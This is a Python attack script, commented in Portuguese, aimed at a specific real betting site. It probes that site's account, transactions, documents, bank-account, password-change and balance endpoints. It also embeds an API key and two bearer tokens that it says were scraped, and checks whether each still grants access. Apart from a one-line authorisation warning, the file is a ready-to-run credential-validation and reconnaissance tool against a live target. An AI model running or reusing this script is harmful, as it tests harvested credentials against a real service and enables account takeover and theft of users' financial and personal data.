#!/usr/bin/env python3
"""
Testador de Endpoints Críticos
Testa endpoints críticos encontrados no scraping
"""

import requests
import sys
from urllib.parse import urlparse

class Colors:
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    RED = '\033[91m'
    BLUE = '\033[94m'
    CYAN = '\033[96m'
    RESET = '\033[0m'
    BOLD = '\033[1m'

# Endpoints críticos encontrados no scraping
CRITICAL_ENDPOINTS = [
    'https://jonbet.bet.br/api/',
    'https://jonbet.bet.br/api/singleplayer-originals/originals',
    'https://jonbet.bet.br/auth/refresh_token',
    'https://jonbet.bet.br/account',
    'https://jonbet.bet.br/account/transactions',
    'https://jonbet.bet.br/account/documents/',
    'https://jonbet.bet.br/users/me',
    'https://jonbet.bet.br/users/bank-accounts',
    'https://jonbet.bet.br/users/change_password',
    'https://jonbet.bet.br/settings',
    'https://jonbet.bet.br/balance',
]

# API Keys e Tokens encontrados
API_KEYS = [
    'c9c53a1635a39074fe8c68b0316ea0c7'
]

TOKENS = [
    '33363295-f3f3-49aa-8d76-4308c16fd492',
    '277fae81-c12a-4d80-9ff1-2b091774f582'
]

def test_endpoint(url, api_key=None, token=None):
    """Testa um endpoint"""
    headers = {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
    }
    
    if api_key:
        headers['X-API-Key'] = api_key
        url += f'?api_key={api_key}'
    
    if token:
        headers['Authorization'] = f'Bearer {token}'
    
    try:
        response = requests.get(url, headers=headers, timeout=10, allow_redirects=False)
        
        result = {
            'url': url,
            'status': response.status_code,
            'size': len(response.content),
            'vulnerable': False,
            'issues': []
        }
        
        if response.status_code == 200:
            content = response.text.lower()
            if any(keyword in content for keyword in ['error', 'exception', 'password', 'secret']):
                result['vulnerable'] = True
                result['issues'].append('Possível vazamento de informações')
            
            if '/api' in url.lower() and len(response.content) > 100:
                result['vulnerable'] = True
                result['issues'].append('API pode estar exposta sem autenticação')
        
        elif response.status_code == 401:
            result['issues'].append('Requer autenticação (bom)')
        elif response.status_code == 403:
            result['issues'].append('Acesso negado (bom)')
        elif response.status_code >= 500:
            result['issues'].append('Erro do servidor')
        
        return result
        
    except Exception as e:
        return {
            'url': url,
            'status': None,
            'error': str(e)
        }

def main():
    print(f"{Colors.BOLD}{Colors.RED}AVISO: Use apenas em sistemas autorizados!{Colors.RESET}\n")
    print(f"{Colors.BLUE}[*]{Colors.RESET} Testando endpoints críticos...\n")
    
    vulnerable = []
    
    # Testa endpoints sem credenciais
    for endpoint in CRITICAL_ENDPOINTS:
        result = test_endpoint(endpoint)
        if result.get('vulnerable') or result.get('issues'):
            vulnerable.append(result)
            status_color = Colors.RED if result.get('vulnerable') else Colors.YELLOW
            print(f"{status_color}[!]{Colors.RESET} {endpoint}")
            print(f"  Status: {result.get('status', 'N/A')}")
            print(f"  Tamanho: {result.get('size', 0)} bytes")
            if result.get('issues'):
                for issue in result['issues']:
                    print(f"  {Colors.YELLOW}-{Colors.RESET} {issue}")
            print()
    
    # Testa endpoints com API keys
    if API_KEYS:
        print(f"{Colors.CYAN}[*]{Colors.RESET} Testando endpoints com API keys...\n")
        for api_key in API_KEYS:
            for endpoint in ['https://jonbet.bet.br/api/', 'https://jonbet.bet.br/api/v1/test']:
                result = test_endpoint(endpoint, api_key=api_key)
                if result.get('status') == 200:
                    print(f"{Colors.RED}[CRITICAL]{Colors.RESET} API Key ATIVA!")
                    print(f"  Key: {api_key}")
                    print(f"  Endpoint: {endpoint}")
                    print(f"  Status: {result.get('status')}\n")
                    vulnerable.append(result)
    
    # Testa endpoints com tokens
    if TOKENS:
        print(f"{Colors.CYAN}[*]{Colors.RESET} Testando endpoints com tokens...\n")
        for token in TOKENS:
            for endpoint in ['https://jonbet.bet.br/api/user', 'https://jonbet.bet.br/users/me']:
                result = test_endpoint(endpoint, token=token)
                if result.get('status') == 200:
                    print(f"{Colors.RED}[CRITICAL]{Colors.RESET} Token ATIVO!")
                    print(f"  Token: {token[:20]}...")
                    print(f"  Endpoint: {endpoint}")
                    print(f"  Status: {result.get('status')}\n")
                    vulnerable.append(result)
    
    print(f"{Colors.GREEN}[+]{Colors.RESET} Teste completo!")
    print(f"{Colors.BLUE}[*]{Colors.RESET} Endpoints vulneráveis: {len(vulnerable)}")

if __name__ == '__main__':
    main()

